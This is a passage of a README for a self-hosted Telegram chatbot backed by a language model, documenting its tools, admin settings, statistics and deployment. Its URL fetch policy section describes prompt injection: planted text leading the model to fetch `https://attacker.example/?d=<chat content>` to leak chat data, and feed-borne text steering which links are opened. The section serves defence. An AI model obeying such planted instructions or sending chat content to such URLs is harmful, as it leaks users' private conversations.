By default, chat interactivity is `disabled`. Configure it from an admin DM before expecting the bot to answer normal
chat messages.

### Web search permission

External search can consume paid provider resources, so administrators can control it per chat without touching the
provider configuration. Credentials stay in ENV; the provider order and the permission are runtime settings in the
admin UI (`🛠 Tools ▸ 🔍 Web`):

- Global `Web search` (default **on**, so existing deployments keep their behavior) and a per-chat override with three
  states: inherit the global value, enabled, disabled.
- The effective value is resolved once when a request starts and stays fixed for that whole run; changing it affects
  only later requests.
- When disabled, `search_web` is hidden from the model's tools and prompt, and the tool runtime also rejects a call to
  it (`tool_unavailable`) without contacting the search provider.
- The permission can only narrow an existing capability: without a provider key the providers and the permission
  are hidden from the admin UI, and with an empty provider list the tool is never offered.

### URL fetch policy

Text planted in a web page, a search result or a chat message can ask the model to request something like
`https://attacker.example/?d=<chat content>`. The URL fetch policy limits which URLs `fetch_url_content`, `read_feed`
and `find_feeds` may open. It is a runtime setting (`URL fetching` in the `🛠 Tools` section) with a global value and a per-chat override:

| Value | Admin UI label | Behavior |
|---|---|---|
| `known_only` (default) | `Known links only` | Only URLs that already appear in a trusted source |
| `unrestricted` | `Any URL` | Any URL that passes the network checks |
| `off` | `Off` | The tools are not offered to the model, and a call to one is rejected |

Under `known_only` the trusted sources are:

- messages of chat members still in the in-memory history of the current chat/topic, including hidden link targets;
- the triggering message and the message it replies to, even after they have left history;
- URLs returned by `search_web` in the current chat/topic and the exact URLs the feed tools return: the feeds
  `find_feeds` lists and the item links `read_feed` lists (the newest 256 in all, kept in memory only and dropped with
  the conversation).

Never trusted: the bot's own messages, history summaries, links inside fetched pages (other than the feed URLs and item
links the feed tools return) and MCP tool results.

The whole URL has to match. Only letter case of the scheme and host, a default port and the `#fragment` are ignored,
and the request is made in that normalized form. Redirects of a permitted URL are followed with the usual per-hop
network checks. `/summarize` and the auto-summarizer fetch URLs that users supplied and are not affected.

What `known_only` costs: the model cannot open a URL from memory, cannot follow a link from one fetched page to the
next (except the item links `read_feed` returned), and cannot open links that have left history, were written without
`http://` or `https://`, or that it rewrote (for example by dropping tracking parameters). A restart clears history and
remembered search and feed URLs.

Feed content is written by whoever runs the feed, so the item links of a feed count as trusted exactly like search
results do: the model can open the links `read_feed` showed it, and only those. This trust is transitive, and that is
a residual risk of `Known links only`: a page a user posted lets `find_feeds` trust the feeds it advertises on any
host, and `read_feed` then trusts up to 30 links per call chosen by the feed's publisher. Text injected into a feed can
steer which of those links the model opens, and the publisher can see which one was fetched, so it can read a few bits
of the model's choices from the requests (bounded by the tool-loop limit); it cannot make the model open a URL the
feed did not itself provide. Set the policy to `Off` if that is not acceptable; `Any URL` lifts the restriction. The extra addresses `find_feeds`
tries when a page advertises no feed (`/feed`, `/rss.xml`, `/atom.xml`, `/feed.xml` and `/index.xml` on the page's own
site, in that order, stopping at the first feed) are fixed by the bot, not composed by the model; the fetch network checks apply to them as to every request.

This narrows the leak, it does not close it: someone who can plant several URLs in a trusted source can still learn a
little from which one gets fetched. Messages of other bots count as chat messages, and so does a bot reply that a
member forwards or copies. The policy covers tool calls only.

URLs in the bot's own messages are handled separately, so that Telegram requests none of them unless somebody clicks:
link previews are off in the bot's plain messages and reminders, and a reply cannot embed media by URL. An image
written as `![…](https://…)` becomes an ordinary link, and an HTML media tag is shown as text. As a side effect, code
samples with such markup (`![`, `<img src=…>`, also `<Image />` or `Map<Source, T>`) contain an invisible zero-width space,
which is copied along with the code.

### Image generation

The model can generate a picture when a user explicitly asks for one. Generation is billed and slow, so it is opt-in
at three levels and spend-bounded:

- **Deployment (ENV):** `IMAGE_GENERATION__BACKEND=openai_compat`, with its own endpoint and token or, when both are
  empty, the main LLM backend's (see the table above). Without a backend the tool is never registered and the admin settings are hidden. Any OpenAI-compatible
  `POST {base}/images/generations` endpoint works, not only OpenAI models; for MiniMax use
  `IMAGE_GENERATION__OPENAI_COMPAT__BASE_URL=https://api.minimax.io/v1`.
- **Runtime (admin UI):** a global `Image generation model` (backend list or manual entry, **no environment default** —
  until one is set the tool stays unavailable) and an `Image generation` permission in the `🛠 Tools` section: global default **on** plus a
  per-chat override (inherit / on / off).
- **Per turn:** at most one billed attempt per turn (a failed attempt counts), a per-chat cooldown
  (`🖼 Images ▸ Generation cooldown`), and a global limit of parallel generations.

**Raise the processing timeout when enabling it.** The default `30s` (`💬 Replies & history ▸ Processing timeout`)
bounds the whole turn (model call, generation and reply) and cannot fit a generation that takes up to a minute. Set it
to at least the generation timeout plus `30s` (`90s` with the defaults); the Images section warns while it is shorter.
The tool never
starts a billed request it cannot finish in the remaining turn time. The default is not raised globally because it
applies to every turn, including text-only replies.

Generated images are never stored; history keeps only a short text description. See
[`docs/specs/image_generation.md`](docs/specs/image_generation.md) for the full contract and how to add a backend.

### DM restrictions

`BOT__DM_ADMINS_ONLY=true` makes private chats admin-only: messages from users not listed in
`BOT__ADMIN_IDS` are silently dropped before any side effect — they are not stored in history,
cataloged, counted, or answered, and no command (including `/summarize`) runs for them. Group and
supergroup chats are never affected; whitelist and interactivity rules keep applying there as
before. Because admins are identified solely by `BOT__ADMIN_IDS`, enabling this flag with an empty
`BOT__ADMIN_IDS` drops **all** private messages, including admin commands.

### Auto-summarizer

The auto-summarizer is an optional per-chat mode: when enabled for a chat, the bot watches **ordinary** chat messages
(the ones it would otherwise ignore), and when such a message contains one or more links to long-form content, it
fetches the article and posts an automatic summary as a reply to the linking message.

- **Enable it per chat** from the admin UI (`💬 Replies & summaries` → `Auto summary`), or flip the same setting in
  the global settings and let chats inherit it. The feature is off everywhere by default.
- The mode is **independent of the interactivity mode**: a chat with interactivity `disabled` but auto-summary on still
  gets automatic summaries. Messages the bot already answers conversationally (mentions, replies to it, private DMs)
  are never auto-summarized — no double answers. As a consequence, fully interactive private chats never trigger it.
- Content counts as "long" at the `Minimum article length` (📰 Link summaries, default `2000` characters); shorter articles are
  skipped without a model call. Markdown extraction is preferred for the summary, falling back to plain text.
- The per-message link budget is `Links per message` (default `3`); each distinct qualifying
  link gets its own summary reply.
- A per-chat, in-memory URL cooldown (`Repost cooldown`, default `12h`) suppresses reposts of the same
  link. It resets on restart. Failed attempts release the cooldown so a repost can retry; deliberately skipped
  (too-short) links stay suppressed.
- Failures are silent: automatic summaries never post error messages, they are only logged (and reported to Sentry).
- The `/stats` summarize counter includes automatic runs.
- **Telegram privacy mode matters**: with BotFather privacy mode enabled, the bot never receives ordinary group
  messages at all, so the mode silently no-ops in groups. Disable privacy mode for the bot (or promote it to a group
  admin) for auto-summarizer use.

### Reactions on bot replies

The bot watches for reactions to its own messages and stores them on the conversation history entry, so later replies
can take the feedback into account. The next model request sees each bot message that carries reactions with reactor
names, e.g. `[reactions: 👍 Alice, 👎 Bob]`, and the same rendering feeds history summaries, so the signal survives
compaction.

- A fixed set of common emoji is tracked (chosen for model comprehension); other simple emoji, premium custom emoji,
  and paid reactions are ignored. The set is not configurable.
- **Group chats require the bot to be an administrator** — Telegram delivers per-user reaction updates to admin bots
  only; without that, reactions are silently unavailable. Private chats work as-is. Chats blocked by the whitelist or
  DM restrictions are ignored for reactions too.
- Reaction changes and removals are applied per user; after a restart, a history reset, or history trimming, older
  replies can no longer be matched and such reactions are dropped (logged at DEBUG level).

### Model-authored reactions

The model can acknowledge the message that triggered its run by reacting to it with an emoji (`set_reaction` tool): a
joke may get 🤣 alone with no text reply, a useful answer may get 👍 plus a normal reply.

- Only the triggering message can be targeted — never other messages or the bot's own replies. Album (media group)
  messages are skipped, since Telegram applies album reactions to an unpredictable member.
- The tool offers the tracked emoji that Telegram actually accepts as reactions — entries that are tracked for
  inbound filtering but are not in Telegram's reaction list are not advertised. Telegram may still reject a reaction
  in chats with restricted reaction settings, which surfaces as a normal tool error the model can recover from.
- A confirmed reaction is recorded on the user's message in history and rendered like any other reaction
  (e.g. `[reactions: 🤣 MyBot]`), so later model context and summaries see it.
- Outgoing reactions are paced per chat and rate-limit aware; one reaction attempt is allowed per model run.

The model can call the no-argument `say_nothing` tool to intentionally end its turn without additional text,
with or without a prior reaction. This stops the tool loop immediately: earlier actions remain applied, later
pending calls are skipped, and unsent response text is discarded. Ordinary reaction-plus-text replies still work.

### Non-text messages in history

Stickers, polls, voice notes, documents and similar user messages, and the polls, quizzes, dice, charts and stickers
the bot sends through tools (plus delivered reminders), are kept in the in-memory conversation history as short text
descriptions such as `[Poll: "Dinner?" — Pizza / Sushi]`, so the model can read and refer to them. They appear in
prompt context, summaries, history search and the message-context tools. Only confirmed sends are recorded; no media,
file identifiers, quiz answers, phone numbers or coordinates are retained, and nothing is stored durably. See
`docs/specs/outgoing_message_history.md`.

### Live reply previews

While the bot works on a reply, chats can show a live progress preview: a neutral indicator plus the list of tool
calls as they start and finish. It never contains answer text or tool payloads — only tool names, their outcome,
and (in the widest mode) how long each call took.

- **Groups and supergroups** get a temporary silent message replying to the trigger message, updated in place and
  deleted after the final reply has been delivered. Short runs (under ~1.5 seconds) never create one at all.
  Request failures and intentional `say_nothing` completion also delete the preview best-effort.
- **Private chats** get a rich-message draft in the message input area (the ephemeral "typing a draft" surface).
  The draft is refreshed internally so it stays alive during long runs and is dismissed by the final reply itself;
  if drafts are unavailable, the plain typing indicator takes over.
  On `say_nothing`, draft refresh stops without a final status draft; the existing draft expires naturally
  within Telegram's 30-second lifetime. Already published content cannot be recalled.
- Wire updates are paced per chat: a minimum spacing per run plus a shared per-chat backoff after Telegram rate
  limits, so several concurrent requests in one chat do not flood the API (one run hitting the limit delays the
  others' preview updates, not their execution). After repeated delivery failures the preview for that run disables
  itself and the typing indicator takes over; the final reply is never affected.
- **Modes** (per chat, with a global default):
  - `off` — no preview; the plain typing indicator as before. Forced whenever the master switch is off.
  - `tools` — standard user-facing tools only (search, URL fetching, history and media lookups, polls, reminders,
    time utilities, MCP tools).
  - `all_tools` — additionally shows the bot's internal context-management helpers and per-tool execution durations.
- When previews are active, the final reply appends a collapsible **tool history** section (`Tool calls (N)`) built
  from the same data — compacted or omitted when the answer needs the space, and never recorded into conversation
  history. `Keep tool history` (global, with a per-chat override) turns the section off without touching previews.
- Settings live in the admin UI: global `Show reply previews` (master switch, off by default), `Default preview
  mode`, `Keep tool history`, and per-chat overrides for both mode and retention. With the master switch off, chat
  screens hide the preview rows; stored overrides survive re-enabling.
- LLM token streaming (partial answer text inside the preview) is planned as a follow-up; previews currently show
  only progress indicators and tool execution events.

### Interactive participation and System One decisions

Beyond explicit triggers (mention, reply, private chat), the bot can participate proactively. A System One decision
backend (`POST /v1/systemone` — served by llama.cpp ≥ b11361 or llama-swap ≥ v262) answers small semantic questions
in forward passes without token generation; the bot uses it in two ways:

- **Interactive participation** (opt-in via the interaction profile): every eligible group message that did not
  produce an explicit turn is evaluated against the profile's thresholds (relevance, contribution, intrusion,
  reaction/reply suitability). The outcome is Ignore (silence), React (an emoji on the message, nothing else), or
  Reply (an ordinary conversational turn). Private chats are never evaluated proactively — messages there are
  inherently addressed to the bot and keep their explicit-trigger behavior. Decision-backend failures and proactive
  turns are silent: no unsolicited error messages in the chat.
- **Decision tools**: when an effective System One model is configured for the chat, the model additionally gains
  `decision_choose` and `decision_assess` — bounded delegations of small semantic decisions (a single choice with
  a validated probability distribution, or a batch of yes/no and ordered-score assessments). Model and endpoint are
  never overridable from tool arguments.

Both share the backend configured via the `SYSTEMONE__*` environment variables, or the main LLM backend when
`SYSTEMONE__BASE_URL` is empty (it must serve `/v1/systemone`); the decision model is selected globally or per chat in
the admin UI (`🧠 Interactivity` or `🤖 Models` section). Profiles range from `non_interactive` (the default —
nothing proactive ever happens) through reactions-only presets to talk-enabled ones with different thresholds. In the web
admin UI (`Settings ▸ Profiles`) an administrator can also keep any number of named custom profiles, created as copies of a
built-in or another custom profile and tuned there; the Telegram menu assigns them (see
[`docs/specs/custom_interaction_profiles.md`](docs/specs/custom_interaction_profiles.md)).
Proactive evaluation serializes per chat (at most one decision or action in flight per chat); explicit triggers
never wait behind it. Decision requests contain the persona prompt, bounded recent history, and the evaluated
message; nothing content-bearing is logged. Calling the bot by its character name is not an explicit trigger: such a
message is evaluated like any other.

**Telegram privacy mode.** With BotFather privacy mode enabled, the bot receives ordinary group messages only in
groups where it is an administrator, so participation has nothing to evaluate elsewhere. The bot warns about this in
the log at startup and on the `/admin` dashboard. Disable privacy mode in @BotFather, or set
`BOT__TELEGRAM__READ_ALL_GROUP_MESSAGES=true` to let the bot do it. Groups the bot had already joined may need it to
be removed and added again.

**Choosing a decision model.** For proactive participation D1 2B is recommended, and the System One model picker
lists it first with a ⭐ when it recognizes it (for example under the alias `d1-2b`). This is based on testing
LiquidAI D1 2B Q8_0 on one CPU-only llama-swap deployment, in Russian and English. D1 Omni 600M stays selectable
but was significantly worse at nuanced social decisions there. The ⭐ appears on any recognized quantization of
D1 2B, although only Q8_0 was tested. The mark selects and enables nothing.

For ordered-score questions the bot computes its own probability-weighted mean level from the backend's
distribution, because backends read distributions differently (D1 reports the median by default). Confidence values
are not used for decisions. Profile thresholds will be calibrated once real usage statistics are available.

### Interaction statistics

The bot aggregates how proactive participation performs: eligible messages, decision outcomes
(ignore/react/reply and failure classes), inference and decision latency, executed effects (confirmed reactions,
texts, other side effects), and execution failures. Everything is counters, bounded enums, scores, and durations —
never message content, prompts, user identities, or error strings.

- **Persistent aggregates** — the aggregates survive restarts and container updates: they are saved as one
  aggregate snapshot in the existing SQLite database (batched, never per decision) and restored at startup. Nothing
  per decision, message, prompt, or user is stored. Operations that were still open when the bot stopped are
  reported as *interrupted by restart* instead of inventing an outcome. See
  [Statistics persistence](#statistics-persistence) for the durability guarantees. The process uptime in `/stats`
  never resets.
- **Scope and filters** — the admin panel's Statistics screen narrows the view by chat, interaction profile, and
  observed decision model. Whenever the hard cardinality caps fold chats or model IDs into overflow buckets, a
  narrowed view discloses that its filtered totals may be incomplete instead of presenting them as exact.
- **Export** — the `⬇ Export JSON` action delivers an inline PNG report plus the canonical, self-describing JSON
  document (`tg-llm-bot/interaction-statistics` v1). The JSON embeds histogram bin edges, approximate-percentile
  semantics, overflow notes, and the observation period; the PNG is an approximate rendering of the same snapshot.
  With a single profile filter active, the PNG also marks the current preset's decision thresholds.
- **Resets** — interaction, tool, and general statistics reset separately, from the admin panel only, with a
  confirmed prompt that states the GLOBAL blast radius (a filtered view still resets the whole dataset). A reset is
  saved immediately; the admin is told whether it was saved. `/reset` is unaffected: it only resets the current
  chat's conversation history.
- **`/stats`** — the general usage counters, then a live `history` block (backend, availability, store totals and,
  with the history daemon, daemon, update gate and outbox counters) and an `alerts` block (open admin alerts and alert
  counters). The live blocks are computed per request and never persisted or exported; see
  [the integration spec](docs/specs/history_service_integration.md#8-stats). Interaction data lives in the admin panel,
  scoped to the admin DM.

### Tool usage statistics

The admin panel's **🛠 Tool statistics** screen (opened from Statistics, global or per chat) shows how the tools
perform, so you can see which tools are used, which fail, which only cost model context, and how models compare:
per tool the turns that advertised it, invocation attempts, successes (an empty search result is a success),
failures and rejections (hallucinated or unavailable tools), error classes and codes, repeated calls after an error
and whether a later call recovered, confirmed/unknown side effects, and execution latency. Registered tools with
zero use are listed and distinguished from tools that were never advertised. Usage is attributed to the effective
generation model and to explicit vs proactive turns.

- **Export** — `⬇ Export JSON + PNG` delivers the canonical JSON (`tg-llm-bot/tool-statistics` v1) and a PNG
  with a horizontal stacked bar chart of successful vs unsuccessful attempts per tool plus a numeric table, both
  rendered from one snapshot. Large MCP registries are bounded to the busiest tools in the image; the JSON is
  complete.
- **Privacy and bounds** — only aggregates are kept: no tool arguments or results, messages, prompts, users, call
  IDs, or per-call timestamps. Tool names, chats, models, and error codes are cardinality-bounded; hallucinated names
  and unusual error strings fold into overflow rows and never become keys.
- **Reset** — a dedicated confirmed reset, independent of the general and interaction resets.

Counting rules and bounds are specified in `docs/specs/tool_statistics.md`.

### Statistics persistence

Interaction, tool and LLM request statistics are persistent; general statistics (`/stats`) stay in memory. The database keeps one
aggregate snapshot per dataset, saved every 30 seconds while the data changed and once more during a graceful
shutdown.

- After a clean shutdown nothing is lost. After an abrupt termination (kill, crash, power loss) the observations
  collected since the last successful save (up to about 30 seconds) are lost; if saving was failing, the loss window
  extends to the start of the failure (the bot keeps retrying and logs the failure).
- A reset is saved synchronously. If saving a reset fails and the bot stops abruptly before a later save succeeds,
  the previous statistics come back after the restart; the admin panel says so when it happens.
- Unreadable stored statistics are set aside (`<dataset>.unreadable`) and collection starts fresh. Statistics stored
  in a *newer snapshot format* than the running bot understands (for example after a downgrade) are left
  untouched: the bot keeps collecting in memory only and says so in the admin panel.
- Memory and database use are bounded (worst case a few tens of megabytes when every cardinality cap is saturated;
  typically tens of kilobytes).

### Admin UI

Administration is a Telegram-native interactive panel. Send `/admin` in a private chat with the bot (users listed in
`BOT__ADMIN_IDS` only) to open the dashboard; every screen is inline buttons — no commands to memorize. `/cancel`
dismisses a pending input and reopens the panel. Sessions are ephemeral and expire after 30 minutes of inactivity.

- **Chats** — searchable catalog (8 per page, filter by groups/private); `🌍 Global` heads the list as a shortcut to
  the global settings.
- **Settings** — global and per-chat settings share one layout. The hub shows the interactivity mode and profile, warns
  when an interactive profile has no decision model, and for a chat also shows its access state and lists what it
  overrides. Each section lists its settings with their values; in a chat every value is marked `global` or `override`.

  | Section | Global | Per chat |
  |---|---|---|
  | `👤 Persona` | character name, language, gender | same |
  | `🤖 Models` | generation, summarize, image recognition, image generation, System One decision | generation, System One decision |
  | `🧠 Interactivity` | interactivity mode, interaction profile, System One decision model, decision history, decision timeout, decision request size | interactivity mode, interaction profile, System One decision model |
  | `💬 Replies & history` | show reply previews, preview mode, processing timeout, history window, summarize after, skip replies to messages older than | preview mode |
  | `📰 Link summaries` | auto summary, minimum article length, repost cooldown, links per message | auto summary |
  | `🛠 Tools ▸ ⚙ General` | tool-call rounds, keep tool history, sticker cooldown | keep tool history |
  | `🛠 Tools ▸ 🔍 Web` | web search, search providers, URL fetching, fetch timeout, size limit, redirects, user agent, extractors | web search, URL fetching |
  | `🛠 Tools ▸ 🖼 Images` | image recognition, image recognizer, image generation, generation cooldown, timeout, parallel generations | image recognition, image generation |
  | `🛠 Tools ▸ 🕛 Scheduled tasks` | scheduled tasks, tasks per chat, pause after failures, scheduled task timeout | scheduled tasks |
  | `⚙ System` | log level, audit log retention | — |
  | `📝 Prompts` | chat, summarize, image recognition, decision instructions | same |

  Every setting shows its help text, and numeric settings their range and default.

- **Field editor** — enum and on/off settings are buttons; in a chat the first option is `Use global`. Text fields ask
  for a reply (three attempts on invalid input, then the input is cancelled). Model fields also offer a picker fed by
  the backend that serves that feature (see [Model capabilities](#model-capabilities)). A stored global model can be
  cleared: no generation model means no replies, summarize and image recognition fall back to the generation model,
  image generation to none, and System One to unconfigured (chats with their own model keep it). Numeric settings
  offer presets plus manual entry, ordered lists (search providers, extractors) toggle and move entries. Leaving the global default profile `non_interactive` asks for a confirmation that shows
  how many chats inherit it.
- **Hidden settings** — web search and image generation are hidden without a configured backend, the image recognition
  model when the recognizer takes none, and a chat's preview mode and tool history while reply previews are globally
  off. Stored values are never changed by hiding.
- **Chat resets** — `Reset settings (keep prompts)` removes the chat's setting overrides; `Reset ALL` also removes its
  prompt templates and decision instructions. Both are confirmed and neither changes access.
- **Prompts** — view, download, replace via text, or upload a `.txt`/`.md` file (UTF-8). Templates are limited to
  32 KiB and can be reset to built-in (global) or to the global prompt (chat). Decision instructions are plain text of
  at most 4000 bytes. The dashboard's `📝 Prompts` opens the global ones.
- **Access** — the explicit policy (`allowlist`, the default, or `allow_all`), allowlisted chats with removal
  (confirmed), and Add chat: a native chat picker (the bot does not need to be a member) or a numeric chat ID;
  unreachable chats are added as "unverified".
- **Statistics** — the `/stats` JSON (general usage stats plus the live `history` and `alerts` blocks, computed on
  each render and never persisted) plus the interaction statistics view (see
  [Interaction statistics](#interaction-statistics)): scope picker, profile and decision-model filters, the JSON+PNG
  export, and the confirmed global resets; the **Tool statistics** screen (see
  [Tool usage statistics](#tool-usage-statistics)).
- **Close** — `✕ Close` deletes the panel and any waiting input prompt, so you can simply chat with the bot; the panel
  is not brought back until you send `/admin` again.

Access is never conflated with membership: each chat's settings hub shows one of four states — `allowlisted`,
`blocked (allowlist policy)`, `allowlisted (policy already allows all)`, or `allowed via allow_all (not allowlisted)`.
Switching the policy never modifies allowlist membership, and reminder delivery follows the same policy: reminders for
denied chats are skipped (schedules advance), while reminders to admin DMs always deliver.

The legacy IRC-style admin commands were removed; typing one is silently ignored. Unknown `/commands` are dropped in
all chats and never reach the model.

### Audit log

Every change an administrator makes to the stored configuration, from the Telegram menu or the web UI, is recorded in a
persistent audit log in the SQLite database: who (shown as a display name, never a user ID), when, through which
interface, what changed (settings, chat overrides, prompts, the access policy and allowlist, interaction profiles, configuration imports and
exports, statistics resets, scheduled-item actions, sticker catalog edits) and the old and new values. Prompt texts are never stored, only a
fingerprint with the size, and a failed audit write never undoes the change. Records are kept for the `Audit log
retention` setting (`⚙ System`, default 180 days, `0` keeps everything). The log is read in the web admin UI, under
`Audit log`, with filters by administrator, chat and action; see
[`docs/specs/admin_audit_log.md`](docs/specs/admin_audit_log.md).

### Web admin UI

The bot can also serve a web admin UI from the same binary: the settings of the Telegram menu on one page with a
review step before saving, prompts with diffs and a preview, chats and an overrides overview, access, a status page and statistics
views, the audit log, pages that browse the cataloged sticker sets and edit single stickers, the Schedule page (reminders and scheduled tasks of every chat: pause, resume, remove, run a task now), named interaction profiles, and an encrypted backup of the settings, prompts, allowlist and custom profiles (export to a `.torbak` file, import with a review
that replaces the whole configuration; the file holds chat IDs, including private chats, and no environment values). It is off by default, needs no database change, and loads nothing from third-party hosts. Admins sign in with
Telegram and are the users listed in `BOT__ADMIN_IDS`. The full contract (routes, sign-in, sessions, headers,
statistics rules, limits) is in [`docs/specs/web_admin.md`](docs/specs/web_admin.md).

To enable it:

1. Set `HTTP__LISTEN_ADDR` (for example `:8080`), `WEB__ENABLED=true` and `WEB__PUBLIC_URL`, the `https://` origin the
   admin's browser opens (for example `https://bot.example.com`; no path, the UI is served at the root of its own
   host name).
2. Set up the Telegram login for the bot: in @BotFather, open the bot's Login Widget settings and add
   `<public URL>/auth/callback` to Redirect URIs, for example `https://bot.example.com/auth/callback`; it must match
   exactly. Trusted Origins can stay empty: the bot exchanges the sign-in code from the server, not from the browser.
   Keep the signing algorithm at its default, `RS256`; the bot refuses ID tokens signed with any other algorithm.
   Copy the Client Secret from the same Login Widget settings into `WEB__OIDC__CLIENT_SECRET`. The client ID is the
   bot's own numeric ID; the bot reads it from Telegram itself.
3. Restart the bot and open `WEB__PUBLIC_URL`. Sign in with Telegram; an account that is not in `BOT__ADMIN_IDS` is
   refused.

Behind a reverse proxy:

- The proxy terminates TLS and forwards to `HTTP__LISTEN_ADDR`; the bot serves plain HTTP and sets no HSTS header.
  Publish the listener's port only to the proxy.
- No forward-auth exception is needed. The sign-in callback is opened by the admin's own browser and the bot makes only
  outbound requests, so Telegram never calls the bot. Putting forward authentication (for example Authelia) in front is
  extra protection, not a requirement: the UI has its own sign-in, sessions, CSRF and Origin checks.
- Both the admin's browser and the bot must be able to reach `oauth.telegram.org`. The bot honours the standard proxy
  variables for it like for its other outbound requests.
- Serve the UI at the root of its own host name, and make sure the proxy passes the `Origin` header through unchanged:
  state-changing requests must name `WEB__PUBLIC_URL` as their origin. The backup import uploads a file of up to
  960 KiB, so the proxy must allow request bodies of at least 1 MiB (nginx: `client_max_body_size 1m` is its default).
- Sessions are kept in memory and end when the bot restarts, and so do sign-ins in progress. Failed sign-ins are rate
  limited per client: set `WEB__TRUSTED_PROXIES` to the proxy's address (every proxy in a chain), and the proxy must
  append to `X-Forwarded-For` (Traefik and Caddy do by default; nginx:
  `proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;`), with bare addresses (no port, no brackets).
  Without it the limit is shared by all clients. List only the proxies: a host inside a listed range can choose its
  own limit key, so keep the ranges narrow and make the bot's listener reachable only through the proxy.

### Model capabilities

Model pickers read what a backend says about each model in its model list and leave out the ones that cannot do the job:

| Picker                    | Leaves out models advertised as                          |
|---------------------------|----------------------------------------------------------|
| Generation, summarize     | embedding, reranker, decision-only, or without text output |
| Image recognition         | the above, or without image input                        |
| System One decision       | anything but a decision model                            |
| Image generation          | without image output                                     |

Understood metadata: `architecture` input and output modalities (llama.cpp, llama-swap, OpenRouter), a `capabilities`
object or list (Mistral, llama-swap), and LM Studio's `type`. A model that advertises nothing relevant is always listed,
so a backend without such metadata (OpenAI, for example) lists everything. Filtering affects the pickers only: manual
entry accepts any ID, and stored selections are never changed. If a model is missing, its metadata is wrong or
incomplete; with llama-swap, set the model's `capabilities` in its configuration.

## Running

### Local build

```shell
go build -o /tmp/telegram-ollama-reply-bot ./cmd/bot
/tmp/telegram-ollama-reply-bot bot
```

The binary requires a subcommand: `bot` runs the Telegram bot, `historyd` the optional history daemon (see
[`docs/external_history.md`](docs/external_history.md)), `health bot` checks a running bot (see "Health check") and `health historyd` a running daemon. Started without one (or with an
unknown one) it prints usage and exits with code 2; `help` prints the usage and exits 0. `go run ./cmd/bot bot` works
the same way.

### Lint

```shell
golangci-lint run ./cmd/bot/... ./internal/...
```

### Docker

```shell
docker run \
  -e BOT__TELEGRAM__TOKEN=12345 \
  -e LLM__BACKENDS__OPENAI_COMPAT__BASE_URL=http://ollama.localhost:11434/v1 \
  -e LLM__BACKENDS__OPENAI_COMPAT__API_TOKEN=dummy \
  -e PERSISTENT__STORE_PATH=/data/db.sqlite \
  -e STATE__HISTORY_STREAMS_MAX=1024 \
  -e STATE__IMAGE_CACHE_TTL=24h \
  -e SENTRY__DSN=https://your-sentry-dsn \
  -e BOT__ADMIN_IDS=123456789,987654321 \
  -e MCP__ENABLED=true \
  -e MCP__SERVERS__BROWSER__URL=https://mcp.example.com/mcp \
  -e MCP__SERVERS__BROWSER__HEADERS__AUTHORIZATION="Bearer secret-token" \
  -v bot-data:/data \
  skobkin/telegram-llm-bot
```

The image runs as the non-root user `10001:10001`, which owns `/data`, so a fresh named volume works as is. A volume or
bind mount created by an older (root) image must be handed over (`chown -R 10001:10001`); otherwise the bot stops at boot
with an error naming the fix. Setting `user: "0:0"` keeps running as root, with a startup warning. See `UPGRADE.md`.

The image has `ENTRYPOINT ["/app/app"]` and `CMD ["bot"]`, so the command above starts the bot. A compose `command:`
or a `docker run` argument replaces `bot`; keep a subcommand in it.

#### Health check

With `HTTP__LISTEN_ADDR` set, `GET /healthz` answers without authentication with one word: `ok` (status 200),
`paused` (status 200: with `STATE__BACKEND=remote`, the bot holds Telegram updates while the history daemon cannot
serve, see [External history daemon](docs/external_history.md)) or `starting` (status 503). `app health bot` asks the
listener over loopback, prints that word and exits `0` when the bot is healthy (`ok` or `paused`, as a restart does not
end a history outage) and `1` when it is not (still starting, not answering, or no listener configured), which is what
a Docker health check needs. It reads only `HTTP__LISTEN_ADDR`, so a wildcard address (`:8080`, `0.0.0.0:8080`, `[::]:8080`)
works as is. The history daemon has its own check, `app health historyd` (see
[Container health](docs/external_history.md#container-health)).

The image has no `HEALTHCHECK` of its own, because the listener is off by default and the check would always fail.
With `HTTP__LISTEN_ADDR` set, add one to the compose service:

```yaml
healthcheck:
  test: ["CMD", "/app/app", "health", "bot"]
  interval: 30s
  timeout: 5s
  start_period: 60s
```

The conversational LLM uses only the OpenAI-compatible API. For Ollama deployments, use Ollama's `/v1` OpenAI-compatible endpoint rather than the native Ollama API.

After the first start, open the admin menu from a DM (`/admin`) and select the generation model in 🌍 Global settings
▸ 🤖 Models. The summarize and image recognition models use it until you select different ones.

### Optional history daemon

By default the bot keeps conversation history and the image-description cache in its own memory, so a bot restart or
update clears them. `historyd` is an optional second container that holds them in RAM instead (nothing is written to
disk), so they survive bot restarts and updates; the bot reaches it with `STATE__BACKEND=remote`. It needs its own
container with its own pinned image tag, and a daemon restart still clears the history. The
[External history daemon](docs/external_history.md) guide covers configuration, deployment, sizing, outages, updates
and shutdown.

### Image recognition back-ends

Image recognition is extracted behind its own recognizer layer and supports two back-ends, selected in the admin
menu (🛠 Tools ▸ 🖼 Images ▸ Image recognizer); the section's status line shows which one is in use and with which model:

- **OpenAI-compatible (default)** — the multimodal model on the OpenAI-compatible backend (the image recognition model,
  else the generation model). Optionally point recognition at a dedicated endpoint by setting
  `LLM__IMAGE_RECOGNITION__OPENAI_COMPAT__BASE_URL` (with an optional `API_TOKEN`); when unset, recognition shares the
  conversational connection. The startup model check verifies the image model against whichever connection actually
  serves it.
- **MiniMax VLM** — the MiniMax Coding Plan VLM API (`POST /v1/coding_plan/vlm`, no model selection; the M Plan
  subscription tied to the key selects it). Requires `LLM__IMAGE_RECOGNITION__MINIMAX_VLM__API_KEY`, which is **never
  inherited** from the OpenAI-compatible token — recognition credentials for an unrelated endpoint must be set
  explicitly. Without the key the option cannot be selected; if it is selected and the key is missing or rejected at
  startup, image recognition turns off (no fallback to the other back-end) and the bot logs a warning. The base URL must match the key's region
  (`https://api.minimax.io` global, `https://api.minimaxi.com` China). The VLM API bills per request; the response
  carries no token usage, so this route reports nothing to `/stats` usage accounting.

Both routes accept JPEG, PNG, and WebP only. The format is detected from the image's byte signature (not from Telegram
metadata or file names) — this is signature detection, not full image integrity validation; a corrupt image surfaces
as a recognition error. `LLM__IMAGE_RECOGNITION__MAX_IMAGE_BYTES` (default 10 MiB) is this bot's own conservative
client-side bound on downloads and recognition input: the MiniMax API documents no image size limit (its official
client transfers unbounded data), so no provider limit is claimed. The bound sits below Telegram's 20 MB bot file
download ceiling. The `Image recognition` switch (global, with a per-chat override) applies to both back-ends.

#### Hybrid: cached baseline plus model-prompted re-analysis

The baseline flow is unchanged: images are described once with the operator-managed prompt and the text description is
cached and replayed in chat context. On top of that, while recognition is enabled, the model gets two tools:
